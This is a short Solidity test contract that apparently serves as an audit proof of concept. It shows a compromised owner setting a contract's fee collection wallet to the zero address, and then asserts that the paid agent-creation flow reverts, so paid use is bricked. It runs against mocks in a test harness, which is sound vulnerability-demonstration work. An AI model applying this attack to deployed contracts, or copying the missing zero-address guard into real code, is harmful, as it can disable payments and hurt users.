// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9012_L10_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(address(this), 1000e18);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Compromised owner attempts to zero out the fee collection wallet.
        vm.prank(address(this));
        blueprint.setFeeCollectionWalletAddress(address(0));

        // If the guard is missing, the wallet is now zero and paid flows brick.
        assertEq(blueprint.feeCollectionWalletAddress(), address(0), "fee wallet not zeroed");

        // Victim's paid createAgentWithToken would now revert (transfer to zero).
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(address(this));
        bool ok = true;
        try blueprint.createAgentWithToken(pid, "prop", address(0), "url", address(mockToken)) {
            ok = true;
        } catch {
            ok = false;
        }
        assertFalse(ok, "paid flow did not brick");
    }
}
